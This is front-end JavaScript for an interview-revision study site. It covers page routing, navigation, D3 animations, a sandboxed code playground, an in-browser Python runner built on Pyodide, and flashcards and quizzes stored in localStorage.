    if(!PATHMODE||FIRST_DONE){const S=typeof SEO==='object'?SEO:{};document.title=info?PAGES[info].title:cx?codeTitle(cx):sub?sub.seo:!m?(S.home||'Interview Revision'):les?(S[les.id]||les.h+': '+m.title+' interview questions'):iqp?qTitle(m,qCount(m)):qz?m.title+' Quiz: '+m.quiz.length+' Interview MCQs with Answers':fc?m.title+' Flashcards: '+m.cards.length+' Quick Revision Cards':(S[m.id]||m.title+' interview questions');}FIRST_DONE=true;
    const __vz=[...document.querySelectorAll('[data-viz]')];if(__vz.length)__d3().then(()=>__vz.forEach(el=>{if(!el.isConnected)return;const f=VIZ[el.dataset.viz];if(!f)return;try{f(el)}catch(err){el.innerHTML='<p class="viz-s">This visual could not load.</p>';console.error(err)}}),()=>__vz.forEach(el=>{el.innerHTML='<p class="viz-s">This visual could not load. Check your connection and reload the page.</p>';}));
    if(qz)quiz(m);
    if(fc)mountCards(m);
    if(les)mountLesson();if(sub)mountSubject(sub);else if(!m&&!info&&!cx)mountHome();if(cx)mountCode(cx);if(iqp)mountQuestions(m);if(info&&PAGES[info].mock)mountMock(PAGES[info].mock);
    if(les)buildRail(les);enhanceCode();
    const r=$('#resetall');if(r)r.onclick=()=>{SC={};saveSC();RENDERED=null;route();};
    window.scrollTo(0,0);const at=PATHMODE&&location.hash.length>1&&document.getElementById(location.hash.slice(1));if(at)at.scrollIntoView();
  }
  ACTIVE=les?les.id:iqp?'questions-'+m.id:qz?'quiz-'+m.id:fc?'cards-'+m.id:null;
  if(m)OPEN.add(m.id);
  if(PATHMODE)$('.brand').href=H('home');$('.tnav').innerHTML=navHTML(H,m?trackOf(m.id).id:sub?sub.id:cx?'practice':info);
  sideNav(m?m.id:info||(cx?'practice':'home'));
  if(ACTIVE){const a=document.querySelector(`#route a[data-l="${ACTIVE}"]`);if(a){a.setAttribute('aria-current','page');const side=$('#side');if(window.innerWidth>900){const r=a.getBoundingClientRect(),sr=side.getBoundingClientRect();if(r.top<sr.top+70||r.bottom>sr.bottom-20)side.scrollTop+=r.top-sr.top-sr.height/2;}}}
  closeMenu();
}

function closeMenu(){const sd=$('#side'),bt=$('#menu-btn');if(sd)sd.classList.remove('open');if(bt){bt.setAttribute('aria-expanded','false');bt.setAttribute('aria-label','Open contents');}const sc=$('.scrim');if(sc)sc.classList.remove('on');}
document.addEventListener('click',e=>{
  const bt=e.target.closest('#menu-btn');
  if(bt){const sd=$('#side'),o=!sd.classList.contains('open');sd.classList.toggle('open',o);bt.setAttribute('aria-expanded',o);bt.setAttribute('aria-label',o?'Close contents':'Open contents');let sc=$('.scrim');if(!sc){sc=document.createElement('div');sc.className='scrim';sc.onclick=closeMenu;document.body.appendChild(sc);}sc.classList.toggle('on',o);return;}
  const tg=e.target.closest('.tog');
  if(tg){const id=tg.dataset.t,o=tg.getAttribute('aria-expanded')!=='true';if(o)OPEN.add(id);else OPEN.delete(id);tg.setAttribute('aria-expanded',o);tg.setAttribute('aria-label',(o?'Collapse ':'Expand ')+tg.closest('.mrow').querySelector('.rname').textContent+' lessons');const u=document.getElementById('sub-'+id);if(u)u.hidden=!o;return;}
  const l=e.target.closest('#route a');
  if(l&&l.getAttribute('href')===H(curId())){e.preventDefault();window.scrollTo({top:0,behavior:'smooth'});closeMenu();}
});

document.addEventListener('click',e=>{const a=e.target.closest('[data-go]');if(!a||e.ctrlKey||e.metaKey||e.shiftKey)return;e.preventDefault();const t=document.getElementById(a.dataset.go);if(t)t.scrollIntoView({behavior:RM()?'auto':'smooth'});});

function hd(el,t,s){el.innerHTML=`<p class="viz-t">${t}</p><p class="viz-s">${s}</p>`;const b=document.createElement('div');el.appendChild(b);return b;}
function segs(parent,label,opts,cur,on){
  const d=document.createElement('div');d.className='ctrls';
  d.innerHTML=(label?`<span class="lbl">${label}</span>`:'')+opts.map(o=>{const v=Array.isArray(o)?o[0]:o,t=Array.isArray(o)?o[1]:o;return `<button class="btn" data-v="${esc(v)}" aria-pressed="${v===cur}">${esc(t)}</button>`}).join('');
  d.onclick=e=>{const b=e.target.closest('button');if(!b)return;d.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x===b));on(b.dataset.v);};
  parent.appendChild(d);return d;
}
function stepper(body,n,draw){
  const stage=document.createElement('div');body.appendChild(stage);
  const ctl=document.createElement('div');ctl.className='step-ctl';
  ctl.innerHTML='<button class="btn" data-a="p">Previous</button><button class="btn pri" data-a="n">Next step</button><button class="btn" data-a="r">Reset</button><span class="cnt"></span>';
  body.appendChild(ctl);let i=0;
  const r=()=>{draw(i,stage);ctl.querySelector('.cnt').textContent='Step '+(i+1)+' of '+n;ctl.querySelector('[data-a=p]').disabled=i===0;ctl.querySelector('[data-a=n]').textContent=i===n-1?'Start over':'Next step';};
  ctl.onclick=e=>{const a=e.target.closest('button');if(!a)return;const k=a.dataset.a;if(k==='p'&&i>0)i--;else if(k==='n')i=i===n-1?0:i+1;else if(k==='r')i=0;r();};
  r();
}
function el(tag,attrs,html){const e=document.createElement(tag);if(attrs)for(const k in attrs)e.setAttribute(k,attrs[k]);if(html!=null)e.innerHTML=html;return e;}
// The interactive homepage, the About/Privacy pages and reading history.
const VKEY='fe-visited-v1';let VIS={ids:[],last:null,plan:'3d'};
try{const v=JSON.parse(localStorage.getItem(VKEY)||'{}');if(v&&Array.isArray(v.ids))VIS=Object.assign(VIS,v);}catch(e){}
const saveVIS=()=>{try{localStorage.setItem(VKEY,JSON.stringify(VIS))}catch(e){}};
const markVisit=id=>{if(!VIS.ids.includes(id))VIS.ids.push(id);VIS.last=id;saveVIS();};
const findLesson=id=>{for(const m of M){const s=m.secs.find(x=>x.id===id);if(s)return{m,s};}return null;};
const qCount=m=>m.secs.reduce((t,s)=>t+(s.iq||[]).length,0);
const homeX=()=>({M,H,MC,esc,vis:VIS.ids,last:VIS.last,sc:SC,plan:VIS.plan});
const home=()=>homeHTML(homeX());
// A plan link on the homepage opens the subject page with that plan chosen.
document.addEventListener('click',e=>{const a=e.target.closest('[data-planlink]');if(!a||e.ctrlKey||e.metaKey||e.shiftKey)return;e.preventDefault();e.stopPropagation();
  const p=PLANS.find(x=>x.id===a.dataset.planlink);VIS.plan=p.id;saveVIS();goTo(planTrack(p));setTimeout(()=>{const t=$('#plans');if(t)t.scrollIntoView();},60);},true);
document.addEventListener('click',e=>{const b=e.target.closest('[data-ivl]');if(b){IVP.lvl=b.dataset.ivl;ivSave();goTo('mock-interview');}});
function mountHome(){
  const dm=$('#dm');if(dm)dm.onclick=e=>{const b=e.target.closest('[data-dm]');if(!b||b.disabled)return;const i=+b.dataset.dm,back=b.matches(':first-child');dm.innerHTML=demoHTML(homeX(),i);(back&&i?dm.querySelector('[data-dm]'):dm.querySelector('.pri')).focus({preventScroll:true});};
  const box=$('#pz');if(!box)return;let i=0,pick=null;
  const draw=()=>{box.innerHTML=puzzleHTML(homeX(),PUZZLES[i],pick);};
  box.onclick=e=>{const b=e.target.closest('[data-k]');if(b&&!b.disabled){pick=+b.dataset.k;draw();const n=box.querySelector('.pz-f a');if(n)n.focus({preventScroll:true});return;}
    if(e.target.closest('[data-next]')){i=(i+1)%PUZZLES.length;pick=null;draw();box.querySelector('[data-k]').focus({preventScroll:true});}};
}
function mountSubject(t){
  const pt=$('#pltabs');if(!pt)return;
  pt.onclick=e=>{const b=e.target.closest('button');if(!b)return;const p=planFor(t,b.dataset.plan);VIS.plan=p.id;saveVIS();pt.innerHTML=planTabs(t,p);$('#planbox').innerHTML=planHTML(homeX(),p);pt.querySelector(`[data-plan="${p.id}"]`).focus();};
}
const infoPage=k=>PAGES[k].mock?mockPageHTML(homeX(),k):`<header class="lhead"><h1>${PAGES[k].h}</h1></header><div class="sec"><div class="prose">${PAGES[k].html}</div></div>${k==='about'?bandHTML(homeX()):''}`;
const LES={};M.forEach(m=>m.secs.forEach(x=>{LES[x.id]=x;x.mod=m;}));
M.forEach(m=>{m.cards=m.secs.flatMap(x=>(x.cards||[]).map((c,i)=>({id:x.id+':'+i,f:c[0],b:c[1],k:x.k,h:x.h})));});
const RM=()=>window.matchMedia&&matchMedia('(prefers-reduced-motion: reduce)').matches;
const HAS_D3=()=>typeof window.d3!=='undefined';
const noD3=b=>{b.insertAdjacentHTML('beforeend','<p class="viz-s">The animation library (D3) did not load, so this visual is unavailable. Check your connection and reload.</p>');};

function ctlBar(){
  const c=document.createElement('div');c.className='pctl';
  c.innerHTML=`<button class="btn pri" data-p="play" aria-label="Play">Play</button><button class="btn" data-p="prev" aria-label="Previous step">‹</button><button class="btn" data-p="next" aria-label="Next step">›</button><input type="range" min="0" value="0" aria-label="Scrub through the animation"><select aria-label="Speed"><option value="0.5">0.5×</option><option value="1" selected>1×</option><option value="2">2×</option></select><span class="pcnt"></span>`;
  return c;
}
function stepPlayer(body,o){
  if(!HAS_D3())return noD3(body);
  const fig=document.createElement('div');fig.className='anim';fig.style.height=o.h+'px';body.appendChild(fig);
  const svg=d3.select(fig).append('svg').attr('width','100%').attr('height',o.h);
  const cap=document.createElement('div');cap.className='step-note';cap.setAttribute('aria-live','polite');
  const c=ctlBar();body.appendChild(c);body.appendChild(cap);
  const n=o.states.length,rg=c.querySelector('input'),pb=c.querySelector('[data-p=play]');rg.max=n-1;
  let i=0,timer=null,speed=1;
  const show=(k,anim)=>{i=k;const d=anim&&!RM()?Math.round((o.dur||650)/speed):0;o.render(svg,o.states[k],d,fig.clientWidth||600,k);cap.innerHTML=o.states[k].cap;rg.value=k;c.querySelector('.pcnt').textContent=(k+1)+' / '+n;};
  const stop=()=>{clearTimeout(timer);timer=null;pb.textContent='Play';pb.setAttribute('aria-label','Play');};
  const tick=()=>{if(i>=n-1){stop();return;}show(i+1,true);timer=setTimeout(tick,(o.states[i].t||2200)/speed);};
  pb.onclick=()=>{if(timer){stop();return;}if(i>=n-1)show(0,false);pb.textContent='Pause';pb.setAttribute('aria-label','Pause');timer=setTimeout(tick,500/speed);};
  c.querySelector('[data-p=prev]').onclick=()=>{stop();if(i>0)show(i-1,true);};
  c.querySelector('[data-p=next]').onclick=()=>{stop();if(i<n-1)show(i+1,true);};
  rg.oninput=()=>{stop();show(+rg.value,true);};
  c.querySelector('select').onchange=e=>{speed=+e.target.value;};
  let lastW=0;const ro=new ResizeObserver(()=>{const w=fig.clientWidth;if(Math.abs(w-lastW)>4){lastW=w;show(i,false);}});ro.observe(fig);
  show(0,false);
  return {show,svg,get i(){return i}};
}
function timePlayer(body,o){
  if(!HAS_D3())return noD3(body);
  const fig=document.createElement('div');fig.className='anim';fig.style.height=o.h+'px';body.appendChild(fig);
  const svg=d3.select(fig).append('svg').attr('width','100%').attr('height',o.h);
  const c=ctlBar();c.querySelector('[data-p=prev]').remove();c.querySelector('[data-p=next]').remove();body.appendChild(c);
  const cap=document.createElement('div');cap.className='step-note';body.appendChild(cap);
  const rg=c.querySelector('input'),pb=c.querySelector('[data-p=play]');rg.max=1000;
  let t=0,tm=null,speed=1,start=0,t0=0;
  const draw=()=>{const W=fig.clientWidth||600;o.draw(svg,t,W);rg.value=Math.round(t*1000);c.querySelector('.pcnt').textContent=Math.round(t*(o.ms||1000))+' ms';if(o.caption)cap.innerHTML=o.caption(t);};
  const stop=()=>{if(tm){tm.stop();tm=null;}pb.textContent='Play';};
  pb.onclick=()=>{if(tm){stop();return;}if(t>=1)t=0;if(RM()){t=1;draw();return;}pb.textContent='Pause';start=0;t0=t;tm=d3.timer(e=>{t=Math.min(1,t0+e*speed/(o.duration||5000));draw();if(t>=1)stop();});};
  rg.oninput=()=>{stop();t=+rg.value/1000;draw();};
  c.querySelector('select').onchange=e=>{speed=+e.target.value;if(tm){stop();pb.onclick();}};
  const ro=new ResizeObserver(draw);ro.observe(fig);
  draw();
  return {set(v){t=v;draw();},replay(){stop();t=0;pb.onclick();},redraw:draw};
}

let PGN=0;
// Python playground. Python (Pyodide) runs in a worker, so a slow or endless program can be stopped and can't freeze the page.
const PYV='314.0.8';let PYW=null,PYRUN=null;
function pyWorker(){
  if(PYW)return PYW;
  const src=`import {loadPyodide} from 'https://cdn.jsdelivr.net/npm/pyodide@${PYV}/pyodide.mjs';
const say=(t,a)=>postMessage({t,a});let n=0,size=0;
const out=t=>{const d=new TextDecoder();return{write(b){const s=d.decode(b,{stream:true});if(s&&size<60000&&n<4000){n++;size+=s.length;say(t,s);if(size>=60000||n>=4000)say('error','\\nToo much output. The rest is hidden.\\n');}return b.length}}};
let py;try{py=await loadPyodide();say('ready')}catch(e){say('fail',String(e))}
onmessage=async e=>{
  n=size=0;
  py.setStdout(out('log'));py.setStderr(out('error'));
  const ns=py.globals.get('dict')();ns.set('__name__','__main__');
  try{await py.runPythonAsync(e.data,{globals:ns,filename:'main.py'});}
  catch(x){const m=String(x.message||x);if(/Errno 29/.test(m))say('error','input() has no keyboard here. Put the value in the code instead.\\n');else if(!/\\nSystemExit/.test(m)){const i=m.indexOf('File "main.py"');say('error',i<0?m:'Traceback (most recent call last):\\n  '+m.slice(i));}}
  py.runPython('import sys; sys.stdout.flush(); sys.stderr.flush()');say('done');ns.destroy();
};`;
  const url=URL.createObjectURL(new Blob([src],{type:'text/javascript'}));
  const w=new Worker(url,{type:'module'});PYW={w,ready:false};
  w.onmessage=e=>{const d=e.data;if(d.t==='ready'){PYW.ready=true;}if(PYRUN)PYRUN(d);};
  w.onerror=e=>{e.preventDefault();if(PYRUN&&!(PYW&&PYW.ready))PYRUN({t:'fail',a:e.message});};
  return PYW;
}
const pyStop=()=>{if(PYW){PYW.w.terminate();PYW=null;}};
function pyground(body,spec){
  body.innerHTML=`<p class="viz-t">${esc(spec.title||'Run it yourself')}</p><p class="viz-s">Real Python, running in your browser. The first run downloads about 6 MB.</p>
  <div class="pg pyg"><div class="pg-ed"><div class="pg-tabs"><span class="pg-name">main.py</span><span style="flex:1"></span><button class="btn" data-a="reset">Reset</button><button class="btn pri" data-a="run">Run</button></div><textarea spellcheck="false" autocapitalize="off" autocorrect="off" aria-label="Python code"></textarea></div>
  <div class="pg-out"><div class="pg-con"><div class="pg-ch">Output</div><pre class="pg-log nocopy" role="log" tabindex="0" aria-label="Output">Press Run to see the output.</pre></div></div></div>`;
  const ta=body.querySelector('textarea'),log=body.querySelector('.pg-log'),btn=body.querySelector('[data-a=run]');ta.value=spec.py;ta.rows=Math.min(26,spec.py.split('\n').length+1);
  let busy=false,timer=0;
  let buf=[],bt=0; // collect output and add it in batches, so a chatty program doesn't slow the page
  const flush=()=>{clearTimeout(bt);bt=0;const f=document.createDocumentFragment();for(const[t,c]of buf){const s=document.createElement('span');if(c)s.className=c;s.textContent=t;f.append(s);}buf=[];log.append(f);log.scrollTop=log.scrollHeight;};
  const put=(t,c)=>{const l=buf[buf.length-1];if(l&&l[1]===c)l[0]+=t;else buf.push([t,c]);if(!bt)bt=setTimeout(flush,40);};
  const end=()=>{flush();busy=false;clearTimeout(timer);PYRUN=null;btn.textContent='Run';};
  const run=()=>{
    if(busy){pyStop();end();put('\nStopped.','pgl error');return;}
    if(PYRUN){pyStop();PYRUN({t:'done'});}
    busy=true;btn.textContent='Stop';log.textContent='';const p=pyWorker();
    const go=()=>{log.textContent='';p.w.postMessage(ta.value);timer=setTimeout(()=>{if(busy){pyStop();end();put('\nStopped after 20 seconds.','pgl error');}},20000);};
    PYRUN=d=>{if(!log.isConnected){end();return;}
      if(d.t==='ready')go();else if(d.t==='log')put(d.a);else if(d.t==='error')put(d.a,'pgl error');
      else if(d.t==='done'){end();if(!log.textContent)put('The program finished without printing anything.');}
      else if(d.t==='fail'){pyStop();end();log.textContent='Python could not be loaded. Check your connection and try again.';console.error(d.a);}};
    if(p.ready)go();else log.textContent='Loading Python. This happens only once per visit.';
  };
  btn.onclick=run;body.querySelector('[data-a=reset]').onclick=()=>{ta.value=spec.py;ta.focus();};
  ta.onkeydown=e=>{
    if(e.key==='Enter'&&(e.ctrlKey||e.metaKey)){e.preventDefault();if(!busy)run();}
    else if(e.key==='Tab'&&!e.shiftKey&&!e.ctrlKey){e.preventDefault();ta.setRangeText('    ',ta.selectionStart,ta.selectionEnd,'end');}
    else if(e.key==='Enter'){const line=ta.value.slice(0,ta.selectionStart).split('\n').pop(),pad=line.match(/^ */)[0]+(line.trimEnd().endsWith(':')?'    ':'');if(pad){e.preventDefault();ta.setRangeText('\n'+pad,ta.selectionStart,ta.selectionEnd,'end');}}
  };
}
window.addEventListener('message',e=>{const d=e.data;if(!d||typeof d!=='object'||!d.pg)return;const out=document.querySelector(`[data-pgout="${d.pg}"]`);if(!out)return;const fr=document.querySelector(`iframe[data-pg="${d.pg}"]`);if(fr&&e.source!==fr.contentWindow)return;
  const row=document.createElement('div');row.className='pgl '+(d.t||'log');row.textContent=(Array.isArray(d.a)?d.a:[String(d.a)]).join(' ');out.appendChild(row);out.scrollTop=out.scrollHeight;});
function playground(body,spec){
  if(spec.py)return pyground(body,spec);
  const id='pg'+(++PGN);const tabs=['html','css','js'].filter(k=>spec[k]!=null);
  const cur={html:spec.html||'',css:spec.css||'',js:spec.js||''};const thin=!!spec.js&&(spec.html||'').replace(/<script[^>]*><\/script>/g,'').trim().length<60,quiet=thin&&!spec.css&&!/document\b|\bbody\b|alert\(|getElementById/.test(spec.js);let tab=spec.tab&&tabs.includes(spec.tab)?spec.tab:thin?'js':tabs[0];
  body.innerHTML=`<p class="viz-t">${esc(spec.title||'Live playground')}</p><p class="viz-s">${esc(spec.sub||'Edit the code. The preview re-runs as you type.')}</p>
  <div class="pg${quiet?' quiet':''}"><div class="pg-ed"><div class="pg-tabs" role="tablist">${tabs.map(k=>`<button role="tab" class="pg-tab" data-k="${k}" aria-selected="${k===tab}">${k.toUpperCase()}</button>`).join('')}<span style="flex:1"></span><button class="btn" data-a="reset" style="min-height:32px;padding:4px 10px;font-size:13px">Reset</button></div><textarea spellcheck="false" aria-label="Code editor"></textarea></div>
  <div class="pg-out"><iframe data-pg="${id}" sandbox="allow-scripts allow-forms" title="Playground preview" style="height:${spec.h||260}px"></iframe><div class="pg-con"><div class="pg-ch">Console</div><div data-pgout="${id}" class="pg-log"></div></div></div></div>`;
  const ta=body.querySelector('textarea'),fr=body.querySelector('iframe'),out=body.querySelector(`[data-pgout="${id}"]`);ta.value=cur[tab];
  const run=()=>{out.innerHTML='';const doc='<!doctype html><meta charset="utf-8"><style>body{font:15px/1.5 system-ui,sans-serif;margin:14px;color:#14161f;background:#fff}button,input,select,textarea{font:inherit}'+cur.css+'<\/style><body>'+cur.html+
    '<script>(function(){var s=function(t,a){try{parent.postMessage({pg:"'+id+'",t:t,a:[].map.call(a,function(x){try{return (x&&typeof x==="object")?JSON.stringify(x):String(x)}catch(e){return String(x)}})},"*")}catch(e){}};["log","warn","error","info"].forEach(function(k){var o=console[k];console[k]=function(){s(k,arguments);try{o.apply(console,arguments)}catch(e){}}});window.addEventListener("error",function(e){s("error",[e.message])});window.addEventListener("unhandledrejection",function(e){s("error",["Unhandled rejection: "+(e.reason&&e.reason.message||e.reason)])});})();<\/script><script>'+cur.js+'<\/script>';
    fr.srcdoc=doc;};
  let deb;ta.oninput=()=>{cur[tab]=ta.value;clearTimeout(deb);deb=setTimeout(run,450);};
  ta.onkeydown=e=>{if(e.key==='Tab'&&!e.shiftKey&&!e.ctrlKey){e.preventDefault();const s=ta.selectionStart;ta.setRangeText('  ',s,ta.selectionEnd,'end');ta.oninput();}};
  body.querySelector('.pg-tabs').onclick=e=>{const b=e.target.closest('[data-k]');if(b){tab=b.dataset.k;body.querySelectorAll('.pg-tab').forEach(x=>x.setAttribute('aria-selected',x===b));ta.value=cur[tab];return;}if(e.target.closest('[data-a=reset]')){cur.html=spec.html||'';cur.css=spec.css||'';cur.js=spec.js||'';ta.value=cur[tab];run();}};
  run();
}

function checks(host,list){
  const st={};
  const draw=()=>{host.innerHTML=list.map((q,qi)=>{const a=st[qi];return `<div class="qcard ck">${qText(q.q)}<div class="qopts">${q.o.map((o,oi)=>{let c='qopt';if(a!=null){if(oi===q.a)c+=' right';else if(oi===a)c+=' wrong';}return `<button class="${c}" data-q="${qi}" data-o="${oi}"${a!=null?' disabled':''}>${esc(o)}</button>`}).join('')}</div>${a!=null?`<p class="qex"><b>${a===q.a?'Correct.':'Not quite.'}</b> ${esc(q.e)}</p>`:''}</div>`}).join('');};
  host.onclick=e=>{const b=e.target.closest('.qopt');if(b&&!b.disabled){st[b.dataset.q]=+b.dataset.o;draw();}};
  draw();
}

function lessonBody(x){
  const P=[];
  if(x.ans)P.push(`<div class="why ans" id="l-ans"><h2 class="lh">Short answer</h2><div class="prose">${x.ans}</div></div>`);
  if(x.why)P.push(`<div class="why" id="l-why"><h2 class="lh">Why it matters</h2><div class="prose">${x.why}</div></div>`);
  if(x.model)P.push(`<div class="model" id="l-model"><h2 class="lh">Mental model</h2><div class="prose">${x.model}</div></div>`);
  P.push(`${x.why?'<h2 class="lh" id="l-how">How it works</h2>':''}<div class="prose">${x.body}</div>`);
  [x.viz].concat(x.viz2||[]).filter(Boolean).forEach(v=>P.push(`<div class="viz" data-viz="${v}"></div>`));
  if(x.play)P.push(`<h2 class="lh" id="l-try">Try it yourself</h2><div class="viz" data-play="${x.id}"></div>`);
  if(x.check)P.push(`<h2 class="lh" id="l-check">Check yourself</h2><div data-check="${x.id}"></div>`);
  if(x.pitfalls)P.push(`<h2 class="lh" id="l-pit">Common pitfalls</h2><div class="pits">${x.pitfalls.map(p=>`<div class="pit"><b>${p[0]}</b><p>${p[1]}</p></div>`).join('')}</div>`);
  if(x.iq)P.push(`<h2 class="lh" id="l-iq">Interview questions</h2><p class="lbl" style="margin:-4px 0 10px">Answer out loud first, then open each one to compare.</p>${x.iq.map((q,i)=>`<details class="iq"><summary><span>${q[0]}${lvChip(x.id,i)}</span></summary><div class="prose">${q[1]}</div></details>`).join('')}${sayHTML(homeX(),x.mod)}`);
  if(x.take)P.push(`<div class="take" id="l-take"><h2 class="lh">Key takeaways</h2><ol>${x.take.map(t=>`<li>${t}</li>`).join('')}</ol></div>`);
  return P.join('');
}
function onThisPage(x){
  if(!x.why)return'';
  const L=[['l-ans','Short answer',x.ans],['l-why','Why'],['l-model','Mental model',x.model],['l-how','How it works'],['l-try','Playground',x.play],['l-check','Check',x.check],['l-pit','Pitfalls',x.pitfalls],['l-iq','Interview Qs',x.iq],['l-take','Takeaways',x.take]].filter(r=>r.length<3||r[2]);
  return `<nav class="toc otp" aria-label="On this page">${L.map(r=>`<a href="#${r[0]}" data-go="${r[0]}">${r[1]}</a>`).join('')}</nav>`;
}
function mountLesson(){
  document.querySelectorAll('[data-play]').forEach(h=>{const x=LES[h.dataset.play];if(x&&x.play)try{playground(h,x.play)}catch(e){console.error(e)}});
  document.querySelectorAll('[data-check]').forEach(h=>{const x=LES[h.dataset.check];if(x&&x.check)checks(h,x.check)});
}

const CKEY='fe-cards-v1';let CM={};try{CM=JSON.parse(localStorage.getItem(CKEY)||'{}')||{}}catch(e){CM={}}
const saveCM=()=>{try{localStorage.setItem(CKEY,JSON.stringify(CM))}catch(e){}};
function cardsPage(m){
  return pageHead(m,'Flashcards',esc(m.title)+' flashcards','Say the answer before you flip the card.<span class="kb"> Space flips it, and the arrow keys move between cards.</span>')+`
  <section class="fcs" id="fcbox"></section>
  <nav class="pnav" aria-label="Flashcard navigation"><a href="${H(m.id)}"><span>Back to</span><b>${esc(m.title)}</b></a><a href="${H('quiz-'+m.id)}"><span>Up next</span><b>${esc(m.title)} quiz</b></a></nav>`;
}
function mountCards(m){
  const box=$('#fcbox');if(!box)return;const mk=CM[m.id]||(CM[m.id]={});
  let order=m.cards.map((c,i)=>i),i=0,flip=false,only=false;
  const list=()=>only?order.filter(k=>mk[m.cards[k].id]==='again'):order;
  const draw=()=>{const L=list();if(i>=L.length)i=Math.max(0,L.length-1);const c=m.cards[L[i]];const know=Object.values(mk).filter(v=>v==='know').length,again=Object.values(mk).filter(v=>v==='again').length;
    const T=m.cards.length,un=T-know-again;
    box.innerHTML=`<div class="qtop"><span>${c?`Card ${i+1} of ${L.length}`:'No cards'}</span><span>${know||again?[know&&know+' known',again&&again+' to review'].filter(Boolean).join(', '):''}</span></div><div class="fcbar" aria-hidden="true">${[['ok',know],['no',again],['',un]].filter(a=>a[1]).map(a=>`<i class="${a[0]}" style="flex:${a[1]}"></i>`).join('')}</div>
    ${!c?'<p class="fc-none">You have no cards left to review. Show all cards to carry on.</p>':`<div class="fc${flip?' flipped':''}" tabindex="0" role="button" aria-label="Flashcard. Press to flip." data-a="flip"><div class="fc-in"><div class="fc-face fc-front"${flip?' aria-hidden="true"':''}><span class="fc-tag">${esc(c.h)}</span><p>${c.f}</p></div><div class="fc-face fc-back"${flip?'':' aria-hidden="true"'}><span class="fc-tag">Answer${mk[c.id]?(mk[c.id]==='know'?', marked as known':', marked for review'):''}</span><p>${c.b}</p></div></div></div>
    <div class="fc-act">${flip?'<button class="cta ghost" data-a="again">Again</button><button class="cta" data-a="know">I know it</button>':'<button class="btn" data-a="prev">Previous</button><button class="cta" data-a="flip">Show answer</button><button class="btn" data-a="next">Next</button>'}</div>`}
    <div class="fc-util"><button data-a="shuffle">Shuffle</button><button data-a="only" aria-pressed="${only}">${only?'Show all cards':`Only cards to review (${again})`}</button><button data-a="resetm">Clear my marks</button></div>`;};
  const act=a=>{const L=list();const c=m.cards[L[i]];
    if(a==='flip')flip=!flip;else if(a==='next'){i=(i+1)%Math.max(1,L.length);flip=false;}else if(a==='prev'){i=(i-1+L.length)%Math.max(1,L.length);flip=false;}
    else if(a==='know'||a==='again'){if(c){mk[c.id]=a;saveCM();}if(!(only&&a==='know'))i=(i+1)%Math.max(1,L.length);flip=false;}
    else if(a==='shuffle'){for(let k=order.length-1;k>0;k--){const j=Math.floor(Math.random()*(k+1));[order[k],order[j]]=[order[j],order[k]];}i=0;flip=false;}
    else if(a==='only'){only=!only;i=0;flip=false;}else if(a==='resetm'){for(const k in mk)delete mk[k];saveCM();}
    draw();const f=box.querySelector('.fc');if(f&&a!=='only'&&a!=='shuffle'&&a!=='resetm')f.focus({preventScroll:true});};
  box.onclick=e=>{const t=e.target.closest('[data-a]');if(t)act(t.dataset.a);};
  box.onkeydown=e=>{if(e.target.closest('.fc')&&(e.key===' '||e.key==='Enter')){e.preventDefault();act('flip');}else if(e.key==='ArrowRight')act('next');else if(e.key==='ArrowLeft')act('prev');};
  draw();
}

if(PATHMODE){
  document.addEventListener('click',e=>{if(e.defaultPrevented||e.button||e.metaKey||e.ctrlKey||e.shiftKey||e.altKey)return;const a=e.target.closest('a[href]');if(!a||a.target||a.hasAttribute('download'))return;const u=new URL(a.href,location.href);if(u.origin!==location.origin||!u.pathname.startsWith(BASE)||u.hash)return;e.preventDefault();if(u.pathname!==location.pathname){history.pushState(null,'',u.pathname);route();}});
  window.addEventListener('popstate',route);
}

let RAILOBS=null;
const slug=t=>t.toLowerCase().replace(/<[^>]+>/g,'').replace(/[^a-z0-9]+/g,'-').replace(/^-|-$/g,'').slice(0,48);
function buildRail(x){
  const rail=$('.rail'),main=$('.doc-main');if(!rail||!main)return;
  const hs=[...main.querySelectorAll('h2.lh, .prose h3, .viz-t')].filter(h=>!h.closest('.qcard'));
  const seen=new Set();
  hs.forEach(h=>{if(!h.id){let id='s-'+slug(h.textContent);while(seen.has(id)||document.getElementById(id))id+='-2';h.id=id;}seen.add(h.id);h.style.scrollMarginTop='84px';});
  rail.innerHTML=`<p>On this page</p><ol>${hs.map(h=>`<li><a href="#${h.id}" data-go="${h.id}" class="${h.tagName==='H2'?'':'sub3'}">${esc((t=>t.charAt(0).toUpperCase()+t.slice(1))(h.textContent.replace(/^Animated: |^Live /,'')))}</a></li>`).join('')}</ol>`;
  if(RAILOBS)RAILOBS.disconnect();
  if(!('IntersectionObserver' in window))return;
  const links=new Map([...rail.querySelectorAll('a')].map(a=>[a.dataset.go,a]));
  RAILOBS=new IntersectionObserver(es=>{es.forEach(e=>{if(e.isIntersecting){rail.querySelectorAll('a.on').forEach(a=>a.classList.remove('on'));const a=links.get(e.target.id);if(a)a.classList.add('on');}});},{rootMargin:'-80px 0px -70% 0px'});
  hs.forEach(h=>RAILOBS.observe(h));
}
function enhanceCode(){
  document.querySelectorAll('#main pre').forEach(p=>{if(p.querySelector('.copy')||p.closest('.pg')||p.classList.contains('nocopy'))return;const b=document.createElement('button');b.className='copy';b.type='button';b.textContent='Copy';b.setAttribute('aria-label','Copy code');
    b.onclick=async()=>{const c=p.querySelector('code')||p;try{await navigator.clipboard.writeText(c.innerText);b.textContent='Copied';}catch(e){b.textContent='Select and copy';}setTimeout(()=>{b.textContent='Copy'},1600);};p.appendChild(b);});
}

function curTheme(){const r=document.documentElement,u=r.getAttribute('data-ui');if(u==='light'||u==='dark')return u;const t=r.getAttribute('data-theme');if(t==='light'||t==='dark')return t;return window.matchMedia&&matchMedia('(prefers-color-scheme: dark)').matches?'dark':'light';}
function applyTheme(n){const r=document.documentElement;r.setAttribute('data-ui',n);r.style.colorScheme=n;syncThemeBtn();}
function syncThemeBtn(){const b=$('#theme-btn');if(!b)return;const t=curTheme();b.setAttribute('data-mode',t);b.setAttribute('aria-label',t==='dark'?'Switch to light theme':'Switch to dark theme');b.title=b.getAttribute('aria-label');}
document.addEventListener('click',e=>{if(!e.target.closest('#theme-btn'))return;const n=curTheme()==='dark'?'light':'dark';applyTheme(n);try{localStorage.setItem('fe-theme',n)}catch(err){}});
try{const st=localStorage.getItem('fe-theme');if(st==='light'||st==='dark')applyTheme(st);}catch(e){}
new MutationObserver(()=>{const u=document.documentElement.getAttribute('data-ui');if(u&&document.documentElement.style.colorScheme!==u)document.documentElement.style.colorScheme=u;syncThemeBtn();}).observe(document.documentElement,{attributes:true,attributeFilter:['data-theme','data-ui','style']});
